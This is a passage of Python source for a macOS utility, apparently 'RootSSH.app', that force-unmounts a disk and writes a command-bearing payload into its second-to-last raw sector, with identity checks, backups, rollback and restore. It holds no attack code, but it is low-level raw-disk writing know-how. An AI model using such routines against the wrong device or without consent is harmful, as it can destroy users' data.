        if not line.startswith('/dev/'):
            continue
        node = line.split()[0]
        if node == '/dev/' + diskname or _re.match(r'/dev/%ss\d+' % _re.escape(diskname), node):
            vols.append(node)
    return vols


def _associated_volumes(diskname: str):
    """核对整盘、分区、合成卷（APFSContainerReference 递归）挂载状态；
    任一查询失败返回 None（未知），与确实无挂载区分。"""
    vols = set()
    m = _mounted_volumes(diskname)
    if m is None:
        return None
    vols.update(m)
    try:
        queue = [diskname]
        seen = set()
        while queue:
            cur = queue.pop(0)
            if cur in seen:
                continue
            seen.add(cur)
            r = _sp.run(['diskutil', 'list', '-plist', '/dev/' + cur], capture_output=True)
            if r.returncode != 0:
                return None
            pl = _plist.loads(r.stdout)
            all_disks = pl.get('AllDisks')
            if not isinstance(all_disks, list):
                return None
            for sub in all_disks:
                sub = str(sub)
                rr = _sp.run(['diskutil', 'info', '-plist', '/dev/' + sub], capture_output=True)
                if rr.returncode != 0:
                    return None
                p2 = _plist.loads(rr.stdout)
                mp = p2.get('MountPoint') or ''
                if mp or p2.get('Mounted') is True:
                    vols.add('/dev/' + sub)
                ref = str(p2.get('APFSContainerReference') or '').strip()
                if ref and ref not in seen:
                    queue.append(ref)
    except Exception:
        return None
    return sorted(vols)


def unmount_volumes(dev: str, info: dict = None):
    """卸载整盘所有卷并核对命令退出码与整盘/关联卷挂载状态；查询失败即未知并失败。
    传入 info 时在关联卷查询之后、卸载命令之前做最终身份/唯一性核对，防止查询期间编号复用先卸载 B。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    before = _associated_volumes(diskname)
    if before is None:
        return dict(before=[], after=[], rc=-1, ok=False,
                    msg='无法核对整盘/关联卷挂载状态（mount 或 diskutil 查询失败）')
    if info is not None:
        okd, whyd = _same_device(dev, info)
        if not okd:
            return dict(before=before, after=[], rc=-1, ok=False,
                        msg='卸载前最终身份/唯一性核对失败：%s（已停止，未执行卸载）' % whyd)
    r = _sp.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname],
                capture_output=True, text=True)
    after = _associated_volumes(diskname)
    ok = (r.returncode == 0 and after is not None and not after)
    msg = (r.stdout + r.stderr).strip()
    if after is None:
        msg = (msg + '；无法核对卸载后关联卷挂载状态').strip('；')
    return dict(before=before, after=(after or []), rc=r.returncode, ok=ok, msg=msg)


def read_payload(dev: str):
    """读载荷所在的整个扇区，返回 (512 字节载荷区, 设备信息, LBA)。"""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    with open(info['raw'], 'rb') as f:
        f.seek(sector_off)
        buf = f.read(bps)
    if len(buf) != bps:
        raise IOError('读扇区失败（只读到 %d / %d 字节）' % (len(buf), bps))
    return buf[in_sector:in_sector + 512], info, lba


def disk_flags(dev: str) -> dict:
    """从 diskutil info -plist 取可写性与设备类型，用于写盘前预检与失败诊断。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    try:
        pl = _plist.loads(out.stdout)
    except Exception:
        return {}
    keep = ('Writable', 'WritableMedia', 'WritableVolume', 'ReadOnlyMedia',
            'ReadOnlyVolume', 'VirtualOrPhysical', 'RemovableMedia',
            'Ejectable', 'Internal', 'DeviceBlockSize', 'TotalSize', 'MediaName',
            'Content', 'TimeMachine', 'OSInternalMedia')
    return {k: pl[k] for k in keep if k in pl}


def open_disk_write(info: dict):
    errs = []
    for path in (info['raw'], info['node']):
        try:
            f = open(path, 'r+b')
            return f, path, errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    raise PermissionError('两条写盘路径都被拒绝：' + '；'.join(errs))


def tcc_hint(euid: int, errs: dict) -> str:
    if all(v == 'ok' for v in errs.values()):
        return ''
    if euid != 0:
        return ('当前进程 euid=%d，不是 root。整盘设备写打开对非 root 一律返回 '
                'EPERM(1)，请确认提权（输入管理员密码）这一步真的执行了' % euid)
    return ('当前进程 euid=0（已是 root）却仍被 EPERM 拒绝，说明是 macOS 的 TCC 策略拦截，'
            'root 不能绕过。解决：系统设置 → 隐私与安全性 → 完全磁盘访问，'
            '添加 RootSSH.app 并勾选，然后完全退出 App 重开')


def diagnose(dev: str) -> dict:
    info = disk_info(dev)
    flags = disk_flags(dev)
    mounts = _associated_volumes(_base_disk(dev).replace('rdisk', 'disk'))
    euid = os.geteuid()
    probes = {}
    for path in (info['raw'], info['node']):
        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            probes[path] = 'ok'
        except OSError as e:
            probes[path] = '%s(%s)' % (e.strerror or e, e.errno)
    return dict(euid=euid, is_root=(euid == 0),
                tcc_hint=tcc_hint(euid, probes),
                device=info['node'], raw=info['raw'], model=info['model'],
                total_bytes=info['total_bytes'], bps=info['bps'],
                sectors=info['sectors'],
                mounted_volumes=(mounts if mounts is not None else None),
                media_id=info.get('media_id') or '',
                writable=flags.get('Writable'), writable_media=flags.get('WritableMedia'),
                read_only_media=flags.get('ReadOnlyMedia'),
                virtual_or_physical=flags.get('VirtualOrPhysical'),
                internal=flags.get('Internal'), ejectable=flags.get('Ejectable'),
                content=flags.get('Content'), time_machine=flags.get('TimeMachine'),
                write_probe=probes)


# ─────────────────── 实际句柄身份核对 / 回退 / 验证 ───────────────────
def _handle_geometry(fd: int):
    """对实际打开的 fd 取块长/块数，返回 (total, bps) 或 None。"""
    import fcntl
    try:
        bps_raw = fcntl.ioctl(fd, 0x40046418, b'\x00' * 4)
        bps = struct.unpack('<I', bps_raw)[0]
        cnt_raw = fcntl.ioctl(fd, 0x40086419, b'\x00' * 8)
        cnt = struct.unpack('<Q', cnt_raw)[0]
        if bps <= 0 or cnt <= 0:
            return None
        return cnt * bps, bps
    except Exception:
        return None


def _same_device(dev: str, info: dict):
    """核对当前设备仍是原设备：必须为 UUID 强身份，介质标识/容量/块长/位置一致。"""
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        return False, '介质标识不足（缺少 UUID），无法可靠确认原设备'
    ok_u, why_u = _confirm_unique_identity(info)
    if not ok_u:
        return False, why_u
    try:
        cur = disk_info(dev)
    except Exception as e:
        return False, '无法读取设备信息（%s）' % e
    if (cur.get('id_source') or identity_strength(cur)) != 'uuid':
        return False, '当前设备缺少 UUID 强身份'
    cur_id = cur.get('media_id') or media_identity(cur)
    if cur_id != (info.get('media_id') or media_identity(info)):
        return False, '介质标识已变化'
    if int(cur.get('total_bytes') or 0) != int(info.get('total_bytes') or 0):
        return False, '容量已变化'
    if int(cur.get('bps') or 0) != int(info.get('bps') or 0):
        return False, '块长已变化'
    try:
        cur_bps, _, cur_in, cur_lba = _geometry(cur)
        exp_bps, _, exp_in, exp_lba = _geometry(info)
    except Exception as e:
        return False, '几何计算失败（%s）' % e
    if (cur_bps, cur_in, cur_lba) != (exp_bps, exp_in, exp_lba):
        return False, '目标几何已变化'
    return True, ''


def _handle_matches(dev: str, info: dict, fd: int):
    """核对实际打开句柄：强身份+路径 rdev 一致+句柄 ioctl 几何与原盘一致+路径身份一致。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return False, why
    try:
        fst = os.fstat(fd)
        paths_ok = False
        for p in (info.get('raw'), info.get('node')):
            if not p:
                continue
            try:
                st = os.stat(p)
                if st.st_rdev == fst.st_rdev:
                    paths_ok = True
                    break
            except OSError:
                pass
        if not paths_ok:
            return False, '打开句柄与设备路径不一致（可能已换盘）'
    except OSError as e:
        return False, '无法核对句柄设备号（%s）' % e
    hg = _handle_geometry(fd)
    if hg is None:
        return False, '无法从打开的句柄读取几何信息'
    exp_bps, _, exp_in, exp_lba = _geometry(info)
    exp_off = exp_lba * exp_bps
    if hg[1] != exp_bps or hg[0] != int(info['total_bytes']):
        return False, '打开句柄的容量/块长与预期不一致'
    h_off = (hg[0] // 512 - 2) * 512
    h_sector = h_off // hg[1] * hg[1]
    if h_sector != exp_off or (h_off - h_sector) != exp_in:
        return False, '打开句柄的目标位置与预期不一致'
    return True, ''


def _rollback_block(dev: str, info: dict, path: str, sector_off: int, bps: int, data: bytes) -> str:
    """回写原扇区并回读验证；每次打开都核对实际句柄身份/几何，弱身份或无法确认时禁止回写。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return '未执行（无法确认原设备身份/几何：%s）' % why
    try:
        f = open(path, 'r+b')
    except OSError as e:
        return '失败（打开设备被拒：%s）' % (e.strerror or e)
    fd = f.fileno()
    err = None
    pre_msg = ''
    try:
        ok2, why2 = _handle_matches(dev, info, fd)
        if not ok2:
            pre_msg = '未执行（打开后无法确认原设备身份/几何：%s）' % why2
        else:
            f.seek(sector_off)
            f.write(bytes(data))
            f.flush()
            os.fsync(f.fileno())
    except OSError as e:
        err = e
    finally:
        try:
            f.close()
        except OSError as e:
            if err is None:
                err = e
    if pre_msg:
        return pre_msg
    if err is not None:
        return '失败（写入/同步/关闭：%s）' % (getattr(err, 'strerror', None) or err)
    # 已执行写回：后续任何无法验证的情况都必须明确报告“已写回但无法验证”，不得称未执行
    try:
        rf = open(path, 'rb')
    except OSError as e:
        return '已写回但无法验证（回读打开被拒：%s）' % (e.strerror or e)
    close_err = None
    try:
        ok3, why3 = _handle_matches(dev, info, rf.fileno())
        if not ok3:
            return '已写回但无法验证（回读句柄无法确认原设备身份/几何：%s）' % why3
        rf.seek(sector_off)
        back = rf.read(bps)
    except OSError as e:
        return '已写回但无法验证（回读：%s）' % (e.strerror or e)
    finally:
        try:
            rf.close()
        except OSError as e:
            close_err = e
    if close_err is not None:
        return '已写回但无法验证（关闭回读句柄失败：%s）' % (close_err.strerror or close_err)
    if len(back) != bps:
        return '已写回但无法验证（回读短读 %d/%d 字节）' % (len(back), bps)
    if back != bytes(data):
        diff = next((i for i in range(bps) if back[i] != data[i]), -1)
        return '已写回但无法验证（回读第 %d 字节不一致）' % diff
    return '成功（已写回原扇区并回读一致）'


def _verify_block(dev: str, info: dict, path: str, sector_off: int, bps: int, expected: bytes):
    """核对原设备与打开句柄身份后整块回读；返回空串表示一致，否则失败原因。"""
    try:
        rf = open(path, 'rb')
    except OSError as e:
        return '重新打开失败（%s）' % (e.strerror or e)
    try:
        ok, why = _handle_matches(dev, info, rf.fileno())
        if not ok:
            return '设备身份/几何无法确认（%s）' % why
        rf.seek(sector_off)
        back = rf.read(bps)
    except OSError as e:
        return '回读失败（%s）' % (e.strerror or e)
    finally:
        try:
            rf.close()
        except OSError as e:
            return '关闭回读句柄失败（%s）' % (e.strerror or e)
    if len(back) != bps:
        return '短读（只读到 %d / %d 字节）' % (len(back), bps)
    if back != bytes(expected):
        diff = next((i for i in range(bps) if back[i] != expected[i]), -1)
        return ('第 %d 字节不一致（读出 0x%02x，应为 0x%02x）'
                % (diff, back[diff] if diff >= 0 else 0, expected[diff] if diff >= 0 else 0))
    return ''


def verify_post_state(header, data, cur: bytes, in_sector: int, bps: int,
                      records) -> str:
    """只接受确切写后摘要且目标载荷/邻区与对应已确认记录一致；不按内容特征猜测。"""
    if len(cur) != bps:
        return '读取当前扇区长度不符（%d/%d 字节）' % (len(cur), bps)
    if bytes(cur) == bytes(data):
        return ''
    hcur = _sha256_hex(cur)
    for rh, rdata in records:
        if rh.get('post_sha256') != hcur:
            continue
        if not _non_target_equal(cur, rdata, in_sector):
            continue
        if _sha256_hex(cur[in_sector:in_sector + 512]) != rh.get('payload_sha256'):
            continue
        return ''
    expected = sorted({rh.get('post_sha256', '')[:12] for rh, _ in records})
    return ('当前盘面摘要与已验证写入记录不符（当前 %s，预期之一 %s），'
            '拒绝恢复；可能已重新分区/被其他数据写入或记录链断裂'
            % (hcur[:12], ','.join(expected)))


def _recheck_frozen(dev: str, frozen: dict, expect: dict = None):
    """锁内复核：必须以首次确认的 frozen 身份/几何为基准逐项比对，禁止改用新目标。"""
    cur = validate_target(dev)
    cur_id = cur.get('media_id') or media_identity(cur)
    frozen_id = frozen.get('media_id') or media_identity(frozen)
    diffs = []
    if cur_id != frozen_id:
        diffs.append('介质标识')
    if (cur.get('id_source') or identity_strength(cur)) != 'uuid':
        diffs.append('标识来源')
    if int(cur.get('total_bytes') or 0) != int(frozen.get('total_bytes') or 0):
        diffs.append('容量')
    if int(cur.get('bps') or 0) != int(frozen.get('bps') or 0):
        diffs.append('块长')
    try:
        _, _, cin, clba = _geometry(cur)
        _, _, fin, flba = _geometry(frozen)
        if (cin, clba) != (fin, flba):
            diffs.append('目标位置')
    except Exception:
        diffs.append('几何')
    if diffs:
        raise IdentityMismatch('锁内复核设备身份/几何与首次确认不一致（%s 已变化：%s），'
                               '已结束操作（未修改原盘）。' % ('、'.join(diffs), dev))
    _check_expect(dev, frozen, expect)


def _evaluate_target_fd(fd: int, info: dict):
    bps, sector_off, in_sector, lba = _geometry(info)
    lay, _ = _layout_from_fd(fd, info)
    tb = _pread_full(fd, bps, sector_off)
    state, reason = _target_state_from_layout(lay, tb, bps, sector_off, bps)
    return state, reason, lay, tb


def _write_locked(dev: str, info: dict, cmd: bytes, allow_dedicated: bool, expect: dict):
    bps, sector_off, in_sector, lba = _geometry(info)
    sec = build_payload_sector(cmd)

    # 卸载前：布局/目标状态与目标块快照
    lay, orig_pre = _layout_snapshot(info, read_target=True)
    state, reason = _target_state_from_layout(lay, orig_pre, bps, sector_off, bps)
    if state == 'forbidden':
        raise IOError('%s。已拒绝写入（未修改原盘）；写入=未执行；验证=未执行；回退=不需要'
                      % reason)
    if state == 'occupied' and not allow_dedicated:
        raise IOError('无法证明目标扇区空闲：%s。继续可能覆盖文件内容或分区元数据，'
                      '已拒绝写入（未修改原盘）。请改用专用空盘，或在确认这是已备份的'
                      '专用盘后明确确认。' % reason)
    layout_sha = lay['fingerprint']

    # 卸载前再次核对身份，防止路径复用先卸载 B
    ok, why = _same_device(dev, info)
    if not ok:
        raise IdentityMismatch('卸载前核对设备身份/几何失败：%s，已停止（未卸载未修改）。' % why)
    _check_expect(dev, info, expect)

    um = unmount_volumes(dev, info)
    if not um.get('ok') or um.get('rc') != 0 or um.get('after'):
        msg = um.get('msg') or ''
        raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止写入（未修改原盘）'
                      % (um.get('rc'), ', '.join(um.get('after') or []) or '无', msg[:200]))
    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

    ok, why = _handle_matches(dev, info, f.fileno())
    if not ok:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消操作（未修改原盘）。' % why)
    _check_expect(dev, info, expect)

    # 卸载后：用已核实句柄重新核对布局、目标状态与目标块内容（防止卸载前判断过期）
    state2, reason2, lay2, orig = _evaluate_target_fd(f.fileno(), info)
    if lay2 is None or not lay2.get('valid'):
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后无法读取有效分区布局（%s），已中止写入（未修改原盘）' % reason2)
    if state2 == 'forbidden':
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后布局检查：%s。已中止写入（未修改原盘）' % reason2)
    if lay2['fingerprint'] != layout_sha:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('卸载后磁盘布局与卸载前不一致，已中止写入（未修改原盘）。')
    if len(orig) != bps or orig != orig_pre:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('卸载后目标扇区内容与卸载前不一致（可能换盘或外部写入），'
                               '已中止写入（未修改原盘）。')
    if state2 == 'occupied' and not allow_dedicated:
        try:
            f.close()
        except OSError:
            pass
        raise IOError('无法证明目标扇区空闲：%s。已拒绝写入（未修改原盘）。' % reason2)
    idle = state2 == 'idle'
    idle_reason = reason2

    buf = None
    kind = ''
    backup_name = ''
    backup_path = ''
    backup_header = None
    err = None
    write_attempted = False
    try:
        if len(orig) != bps:
            raise IOError('读原扇区失败（只读到 %d / %d 字节），未写入；'
                          '写入=未执行；验证=未执行；回退=不需要' % (len(orig), bps))
        kind = classify_sector_kind(orig[in_sector:in_sector + 512])
        expected_post = bytearray(orig)
        expected_post[in_sector:in_sector + 512] = sec
        prev = resolve_prev_chain(info, lba, in_sector, sector_off, layout_sha, orig, kind)
        chain_id = prev['chain_id'] if prev else secrets.token_hex(16)
        prev_id = prev['prev_record_id'] if prev else ''
        prev_sha = prev['prev_sha256'] if prev else ''
        backup_name, backup_path, backup_header = save_backup(
            kind, orig, info, lba, in_sector, sector_off, dev,
            layout_sha, _sha256_hex(expected_post), _sha256_hex(sec),
            chain_id=chain_id, prev_record_id=prev_id, prev_sha256=prev_sha)
        # 写入前再次核对句柄身份、布局与目标块未被外部修改
        okr, whyr = _handle_matches(dev, info, f.fileno())
        if not okr:
            raise IdentityMismatch('写入前句柄身份复核失败：%s（未修改原盘）' % whyr)
        lay_r, _ = _layout_from_fd(f.fileno(), info)
        if not lay_r or not lay_r.get('valid') or lay_r['fingerprint'] != layout_sha:
            raise IdentityMismatch('写入前磁盘布局与筛选时不一致（未修改原盘）')
        if _pread_full(f.fileno(), bps, sector_off) != orig:
            raise IdentityMismatch('写入前目标块内容与读取时不一致（未修改原盘）')
        buf = bytearray(orig)
        buf[in_sector:in_sector + 512] = sec
        write_attempted = True
        f.seek(sector_off)
        f.write(bytes(buf))
        f.flush()
        os.fsync(f.fileno())
    except Exception as e:
        err = e
    finally:
        try:
            f.close()
        except Exception as e:
            if err is None:
                err = e
    if err is not None:
        if not write_attempted:
            msg = str(err)
            if isinstance(err, IdentityMismatch):
                raise err
            if '未修改原盘' in msg or '未写入' in msg or '写入=未执行' in msg:
                raise err if isinstance(err, IOError) else IOError(msg)
            raise IOError('写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
        rb = _rollback_block(dev, info, used, sector_off, bps, orig)
        reason_ex = getattr(err, 'strerror', None) or err
        raise IOError('写 %s 失败（%s）；写入=失败；验证=未执行；回退=%s'
                      % (used, reason_ex, rb))

    verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(buf))
    if verify_err:
        rb = _rollback_block(dev, info, used, sector_off, bps, orig)
        raise IOError('回读校验失败：%s；写入=成功；验证=失败；回退=%s' % (verify_err, rb))

    # 写入与整块回读一致后，才把预备记录原子确认为已验证记录
    try:
        backup_header = confirm_backup(backup_path, backup_header, orig)
    except Exception as ce:
        rb = _rollback_block(dev, info, used, sector_off, bps, orig)
        raise IOError('备份记录确认失败（%s）；写入=成功；验证=一致；回退=%s'
                      % (str(ce), rb))

    return dict(info=info, lba=lba, backup=backup_name, unmounted=um.get('before') or [],
                path=used, kind=kind, idle=idle, idle_reason=idle_reason,
                in_sector=in_sector, layout_sha256=layout_sha,
                record_id=backup_header.get('record_id'),
                write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                rollback_state='不需要')


def write_tail(dev: str, cmd: bytes, allow_dedicated: bool = False, expect: dict = None):
    """只写磁盘 N-2 扇区；设备级共享锁覆盖复核/布局/卸载/变更/验证/回退全程。
    始终以首次确认的 info 为基准，锁内变化即结束，禁止改用新目标。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        return _write_locked(dev, info, cmd, allow_dedicated, expect)


def _restore_locked(dev: str, info: dict, header, data: bytes, expect: dict):
    bps, sector_off, in_sector, lba = _geometry(info)
    validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
    data = bytes(data)
    lay_now, cur_pre = _layout_snapshot(info, override=(sector_off, in_sector, data),
                                        read_target=True)
    if not lay_now or not lay_now.get('valid') or lay_now['fingerprint'] != header.get('layout_sha256'):
        raise IOError('磁盘分区布局已变化或无法确认（备份 %s，当前 %s），拒绝恢复；'
                      '写入=未执行；验证=未执行；回退=不需要'
                      % (str(header.get('layout_sha256'))[:12],
                         (lay_now or {}).get('fingerprint', '')[:12] or '未知'))
    meta_desc = _layout_meta_overlap(lay_now, sector_off, bps)
    if meta_desc:
        raise IOError('不支持的布局：目标扇区落在 %s，本版本禁止恢复覆盖 GPT 元数据的备份；'
                      '写入=未执行；验证=未执行；回退=不需要' % meta_desc)
    if len(cur_pre) != bps:
        raise IOError('读取当前目标块失败（%d/%d 字节），未写入；写入=未执行；验证=未执行；回退=不需要'
                      % (len(cur_pre), bps))

    ok, why = _same_device(dev, info)
    if not ok:
        raise IdentityMismatch('卸载前核对设备身份/几何失败：%s，已停止（未卸载未修改）。' % why)
    _check_expect(dev, info, expect)

    um = unmount_volumes(dev, info)
    if not um.get('ok') or um.get('rc') != 0 or um.get('after'):
        msg = um.get('msg') or ''
        raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止恢复（未修改原盘）'
                      % (um.get('rc'), ', '.join(um.get('after') or []) or '无', msg[:200]))
    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

    ok, why = _handle_matches(dev, info, f.fileno())
    if not ok:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消恢复（未修改原盘）。' % why)
    _check_expect(dev, info, expect)

    # 卸载后用已核实句柄复核布局、目标块
    lay2, _ = _layout_from_fd(f.fileno(), info, override=(sector_off, in_sector, data))
    if not lay2 or not lay2.get('valid') or lay2['fingerprint'] != header.get('layout_sha256'):
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后磁盘布局与备份记录不一致或无法确认，已拒绝恢复（未修改原盘）；'
                      '写入=未执行；验证=未执行；回退=不需要')
    cur = _pread_full(f.fileno(), bps, sector_off)
    if len(cur) != bps:
        try:
            f.close()
        except OSError:
            pass
        raise IOError('读取当前扇区失败（只读到 %d / %d 字节），未写入；'
                      '写入=未执行；验证=未执行；回退=不需要' % (len(cur), bps))
    if cur != cur_pre:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('卸载后目标扇区内容与卸载前不一致（可能换盘或外部写入），'
                               '已中止恢复（未修改原盘）。')

    new_block = None
    err = None
    write_attempted = False
    try:
        if bytes(cur) == data:
            pass
        else:
            records = allowed_post_states(header, data, info, lba, in_sector, sector_off)
            post_err = verify_post_state(header, data, cur, in_sector, bps, records)
            if post_err:
                raise IOError('%s；写入=未执行；验证=未执行；回退=不需要' % post_err)
            # 写入前重新核对句柄、布局与整块内容与筛选时一致
            okr, whyr = _handle_matches(dev, info, f.fileno())
            if not okr:
                raise IdentityMismatch('恢复写入前句柄身份复核失败：%s（未修改原盘）' % whyr)
            lay_r, _ = _layout_from_fd(f.fileno(), info, override=(sector_off, in_sector, data))
            if (not lay_r or not lay_r.get('valid')
                    or lay_r['fingerprint'] != header.get('layout_sha256')):
                raise IdentityMismatch('恢复写入前磁盘布局与筛选时不一致（未修改原盘）')
            if _pread_full(f.fileno(), bps, sector_off) != cur:
                raise IdentityMismatch('恢复写入前目标块内容与筛选时不一致（未修改原盘）')
            new_block = bytearray(cur)
            new_block[in_sector:in_sector + 512] = data[in_sector:in_sector + 512]
            write_attempted = True
            f.seek(sector_off)
            f.write(bytes(new_block))
            f.flush()
            os.fsync(f.fileno())
    except Exception as e:
        err = e
    finally:
        try:
            f.close()
        except Exception as e:
            if err is None:
                err = e
    if err is not None:
        if not write_attempted:
            msg = str(err)
            if isinstance(err, IdentityMismatch):
                raise err
            if '未写入' in msg or '写入=未执行' in msg:
                raise err if isinstance(err, IOError) else IOError(msg)
            raise IOError('恢复写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
        rb = _rollback_block(dev, info, used, sector_off, bps, cur)
        reason_ex = getattr(err, 'strerror', None) or err
        raise IOError('恢复写入失败（%s）；写入=失败；验证=未执行；回退=%s' % (reason_ex, rb))
    if not write_attempted:
        verify_err = _verify_block(dev, info, used, sector_off, bps, data)
        if verify_err:
            raise IOError('恢复后回读校验失败（已是原文）：%s；写入=未执行（已是原文）；验证=失败；回退=不需要'
                          % verify_err)
        return dict(lba=lba, path=used, in_sector=in_sector,
                    write_state='未执行（已是原文）',
                    verify_state='一致（整块 %d 字节）' % bps, rollback_state='不需要')

    verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(new_block))
    if verify_err:
        rb = _rollback_block(dev, info, used, sector_off, bps, cur)
        raise IOError('恢复后回读校验失败：%s；写入=成功；验证=失败；回退=%s'
                      % (verify_err, rb))
    return dict(lba=lba, path=used, in_sector=in_sector,
                write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                rollback_state='不需要')


def restore_sector(dev: str, header, data: bytes, expect: dict = None):
    """直接恢复接口：设备级锁 + 冻结身份 + 复核后恢复。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        return _restore_locked(dev, info, header, data, expect)


def restore_auto(dev: str, expect: dict = None, bak_path: str = None):
    """恢复入口：设备级锁覆盖期望核对、备份选择/解析、复核、变更、验证、回退全程；
    锁内始终以首次身份为基准，变化即结束，禁止改用新目标。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        if bak_path:
            if not os.path.exists(bak_path):
                raise ValueError('备份文件不存在：%s' % bak_path)
            with open(bak_path, 'rb') as f:
                header, data = parse_backup(f.read())
            bps = int(info['bps'] or 512)
            sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
            validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
            path = bak_path
        else:
            path, header, data = find_backup_for_disk(dev, info)
        r = _restore_locked(dev, info, header, data, expect)
        r['backup'] = path
        return r
